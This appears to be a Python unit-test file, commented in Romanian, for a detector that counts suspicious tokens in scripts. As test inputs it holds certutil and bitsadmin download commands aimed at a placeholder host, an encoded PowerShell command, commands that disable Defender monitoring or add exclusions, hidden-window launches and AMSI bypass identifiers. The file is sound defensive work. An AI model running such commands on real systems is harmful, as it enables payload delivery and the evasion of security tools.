"""
Blocul scripturilor: clasele de tokeni, evadarea, liniile, textul non-ASCII.

Testele cheamă direct pdp.script.extract cu extensia deja normalizată. Tokenii
AMSI se compun din bucăți, ca nici fișierul acesta să nu arate ca o unealtă de
ocolire.
"""

import unittest

from pdp import script
from pdp.schema import ScriptLanguage
from tests.pdp_support import fixture


def _script(text: str, extension: str = "ps1") -> dict:
    return dict(script.extract(text.encode("utf-8"), extension).block)


def _fixture_block(name: str) -> dict:
    return dict(script.extract(fixture(name), name.rsplit(".", 1)[1]).block)


class ScriptTests(unittest.TestCase):
    def test_the_fixtures(self) -> None:
        tokens = _fixture_block("tokens.ps1")
        self.assertEqual(tokens["language"], ScriptLanguage.PS1)
        self.assertEqual(
            (
                tokens["download_tokens"], tokens["dynamic_exec_tokens"],
                tokens["encoding_tokens"], tokens["char_code_tokens"],
                tokens["evasion_tokens"],
            ),
            (3, 2, 2, 2, 1),
        )

        carets = _fixture_block("carets.bat")
        self.assertGreater(carets["escape_density"], 1000)

        vbs = _fixture_block("chars.vbs")
        self.assertEqual(
            (vbs["char_code_tokens"], vbs["dynamic_exec_tokens"], vbs["evasion_tokens"]),
            (12, 1, 1),
        )

        js = _fixture_block("minified.js")
        self.assertEqual(js["char_code_tokens"], 11)
        self.assertEqual(js["dynamic_exec_tokens"], 1)   # eval(, nu re.exec(
        self.assertGreater(js["longest_line"], 4096)
        self.assertEqual(js["escape_density"], 0)

        python = _fixture_block("plain.py")
        self.assertEqual(
            (python["download_tokens"], python["dynamic_exec_tokens"], python["encoding_tokens"]),
            (1, 1, 1),
        )

        unicode = _fixture_block("unicode.ps1")
        self.assertEqual(unicode["dynamic_exec_tokens"], 1)
        self.assertGreater(unicode["non_ascii_ratio"], 0)

    def test_method_calls_are_not_dynamic_execution(self) -> None:
        block = _script(
            "cursor.execute(sql)\npattern.exec(text)\nwindow.eval(x)\n"
            "ShellExecute(h)\nexecuteGlobal2(x)\n",
            "py",
        )
        self.assertEqual(block["dynamic_exec_tokens"], 0)

        block = _script("exec(code)\neval (x)\nExecute(s)\nExecuteGlobal(s)\n", "vbs")
        self.assertEqual(block["dynamic_exec_tokens"], 4)

    def test_word_boundaries(self) -> None:
        block = _script("Start-Process iexplore.exe\n# confirm the firmware\n")
        self.assertEqual(block["dynamic_exec_tokens"], 0)
        self.assertEqual(block["download_tokens"], 0)

    def test_encoded_command_needs_base64_after_it(self) -> None:
        payload = "VwByAGkAdABlAC0ATwB1AHQAcAB1AHQA"
        for line, expected in (
            (f"powershell -e {payload}", 1),
            (f"powershell -EncodedCommand {payload}", 1),
            (f"powershell -EnC '{payload}'", 1),
            (f"powershell /enc {payload}", 1),
            ("powershell -e short", 0),
            ("xcopy /e SourceDirectoryLongName dest", 0),
            ("robocopy src dst /e /copyall", 0),
        ):
            with self.subTest(line=line):
                self.assertEqual(_script(line + "\n", "bat")["encoding_tokens"], expected)

    def test_download_tokens_on_one_line(self) -> None:
        block = _script(
            "certutil -urlcache -f http://x.invalid/a a\n"
            "bitsadmin /transfer job http://x.invalid/a C:\\a\n"
            "certutil -decode a.b64 a.bin\n",
            "cmd",
        )
        self.assertEqual(block["download_tokens"], 2)
        self.assertEqual(block["encoding_tokens"], 1)

    def test_evasion_tokens(self) -> None:
        amsi = "Amsi" + "Utils " + "amsi" + "InitFailed " + "Amsi" + "ScanBuffer"
        block = _script(
            amsi + "\n"
            "Set-MpPreference -DisableRealtimeMonitoring $true\n"
            "Add-MpPreference -ExclusionPath C:\\x\n"
            "powershell -WindowStyle Hidden -c 1\n"
            "powershell -win hidden -c 1\n"
        )
        self.assertEqual(block["evasion_tokens"], 7)

    def test_from_char_code_counts_its_arguments(self) -> None:
        self.assertEqual(_script("String.fromCharCode()\n", "js")["char_code_tokens"], 0)
        self.assertEqual(_script("String.fromCharCode(1, 2,3)\n", "js")["char_code_tokens"], 3)

    def test_counts_are_capped(self) -> None:
        self.assertEqual(_script("IEX 1\n" * 300)["dynamic_exec_tokens"], 255)

    def test_ascii_only_case_folding(self) -> None:
        # Semnul Kelvin (U+212A) se potrivește cu „k" în modul Unicode, iar tabelele
        # Unicode diferă între 3.12 și 3.14; cu re.ASCII nu se potrivește nicăieri.
        self.assertEqual(_script("Invo\u212ae-Expression x\n")["dynamic_exec_tokens"], 0)

    def test_byte_order_marks(self) -> None:
        text = "IEX 'a'\n"
        big_endian = script.extract(b"\xfe\xff" + text.encode("utf-16-be"), "ps1").block
        utf8_bom = script.extract(b"\xef\xbb\xbf" + text.encode(), "ps1").block

        self.assertEqual(big_endian["dynamic_exec_tokens"], 1)
        self.assertEqual(utf8_bom["dynamic_exec_tokens"], 1)
        self.assertEqual(utf8_bom["non_ascii_ratio"], 0)

    def test_escape_density_is_language_specific(self) -> None:
        self.assertGreater(_script("a`b`c`d\n", "ps1")["escape_density"], 0)
        self.assertEqual(_script("a`b`c`d\n", "js")["escape_density"], 0)
        self.assertEqual(_script("a^b^c^d\n", "ps1")["escape_density"], 0)
        self.assertEqual(_script("a^b\n", "cmd")["escape_density"], 3333)

    def test_lines_split_on_cr_or_lf(self) -> None:
        self.assertEqual(_script("abc\rdefgh\r\nij\n")["longest_line"], 5)


if __name__ == "__main__":
    unittest.main()
